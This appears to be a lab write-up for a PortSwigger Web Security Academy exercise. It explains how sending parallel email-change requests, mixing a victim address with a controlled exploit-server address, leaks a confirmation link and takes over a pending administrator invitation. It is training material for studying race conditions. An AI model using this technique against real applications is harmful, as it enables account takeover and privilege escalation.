---
title: "Single-Endpoint Race Condition | PortSwigger"
description: >-
  Single-Endpoint Race Condition notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: stopwatch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Single-Endpoint Race Condition

### Single-endpoint Race Conditions

{% embed URL="https://portswigger.net/web-security/race-conditions/lab-race-conditions-single-endpoint" %}

### Lab Context

The email address change feature contains a **race condition** that allows you to associate an arbitrary address with our account.

A user with the address **carlos@ginandjuice.shop** has a **pending invitation** to become an administrator, but **has not yet created an account**. /
So if someone gets to **resell this address**, it automatically retrieves the **admin rights**.

### Objective

1. Find a race condition to claim an arbitrary email address.
2. Change the account email to **carlos@ginandjuice.shop**.
3. Access the **Admin panel**.
4. Delete user **carlos**.

Provided credentials: **wiener:peter**/
Access to an email client for addresses **@exploit-...exploit-server.net**.

### Normal Email Change Flow

The first attempt is to change the e-mail to a controlled address:

* New address:/
  `wiener@exploit-0a10009b04efd21981a1bafc0102005d.exploit-server.net`

<figure><img src="../../.gitbook/assets/{B9965F27-F99E-4E23-9E7D-9F2E94C7F043}.png" alt=""><figcaption></figcaption></figure>

Application response:

> “Please click the link in your email to confirm the change of e-mail to …”

<figure><img src="../../.gitbook/assets/{B366E8CE-D8D9-4D46-942E-63B9BB8FE44B}.png" alt=""><figcaption></figcaption></figure>

An e-mail comes with a confirmation link, for example:/
`/confirm-email?user=wiener&token=ob0dI7AMlwX2Y2uw`

Once the link is clicked:

> “Your email has been successfully updated”

<figure><img src="../../.gitbook/assets/{5AB7B670-A429-47DB-A72F-80B5111784B6}.png" alt=""><figcaption></figcaption></figure>

Behind, the request looks like:

```bash
email=wiener%40exploit-0a10009b04efd21981a1bafc0102005d.exploit-server.net&csrf=UoUvroZsYvL6IJPN7GKumJSoEuLFdBYk
```

### Baseline Test without Racing

We send several email change requests, with different emails (test1, test2,... test20), each separate, and the confirmations received correspond well to the addresses requested.

<figure><img src="../../.gitbook/assets/{B58C2B7C-B60C-4F1F-829B-5096C98DAC0A}.png" alt=""><figcaption></figcaption></figure>

```bash

email=test1@exploit-0a10009b04efd21981a1bafc0102005d.exploit-server.net&csrf=UoUvroZsYvL6IJPN7GKumJSoEuLFdBYk

email=test2@exploit-0a10009b04efd21981a1bafc0102005d.exploit-server.net&csrf=UoUvroZsYvL6IJPN7GKumJSoEuLFdBYk

email=test3@exploit-0a10009b04efd21981a1bafc0102005d.exploit-server.net&csrf=UoUvroZsYvL6IJPN7GKumJSoEuLFdBYk

email=test4@exploit-0a10009b04efd21981a1bafc0102005d.exploit-server.net&csrf=UoUvroZsYvL6IJPN7GKumJSoEuLFdBYk

email=test5@exploit-0a10009b04efd21981a1bafc0102005d.exploit-server.net&csrf=UoUvroZsYvL6IJPN7GKumJSoEuLFdBYk

email=test6@exploit-0a10009b04efd21981a1bafc0102005d.exploit-server.net&csrf=UoUvroZsYvL6IJPN7GKumJSoEuLFdBYk

email=test7@exploit-0a10009b04efd21981a1bafc0102005d.exploit-server.net&csrf=UoUvroZsYvL6IJPN7GKumJSoEuLFdBYk

email=test8@exploit-0a10009b04efd21981a1bafc0102005d.exploit-server.net&csrf=UoUvroZsYvL6IJPN7GKumJSoEuLFdBYk
.....

email=test20@exploit-0a10009b04efd21981a1bafc0102005d.exploit-server.net&csrf=UoUvroZsYvL6IJPN7GKumJSoEuLFdBYk
```

<figure><img src="../../.gitbook/assets/{9FCBD891-6314-4A27-BB9C-4E2E9E301C6F}.png" alt=""><figcaption></figcaption></figure>

But when you execute these same requests **in parallel**, an unexpected behavior appears: you sometimes receive confirmations that do not match the right recipient.

<figure><img src="../../.gitbook/assets/{C1955487-7C79-46C5-AA7F-4E5AB76649ED}.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (87).png" alt=""><figcaption></figcaption></figure>

### Analysis of the Race Condition

The observed behaviour suggests processing in two phases**:

1. A phase that **prepares/writes** confirmation e-mail
2. A phase that **determines which address** e-mail is sent

By sending a batch of requests in parallel, we manage to cross these two phases: the content of an email can be associated with another destination address.

Principle: send in parallel a mix of requests containing:

Part with:

```bash
email=carlos@ginandjuice.shop&csrf=UoUvroZsYvL6IJPN7GKumJSoEuLFdBYk
```

Another part with a controlled address:

```bash
email=test@exploit-0a10009b04efd21981a1bafc0102005d.exploit-server.net&csrf=UoUvroZsYvL6IJPN7GKumJSoEuLFdBYk
```

Result: we receive an e-mail stating:

> “To confirm your email change to **carlos@ginandjuice.shop**, click the link below”

<figure><img src="../../.gitbook/assets/{F5E0B96B-0ACE-47EE-8C3F-E268A7538D29}.png" alt=""><figcaption></figcaption></figure>

So we get the **confirmation link** for Carlos' address and we can finalize the change of email to **carlos@ginandjuice.shop**.

<figure><img src="../../.gitbook/assets/{A07FCA9E-56F0-4753-BA33-FF61670FA998}.png" alt=""><figcaption></figcaption></figure>
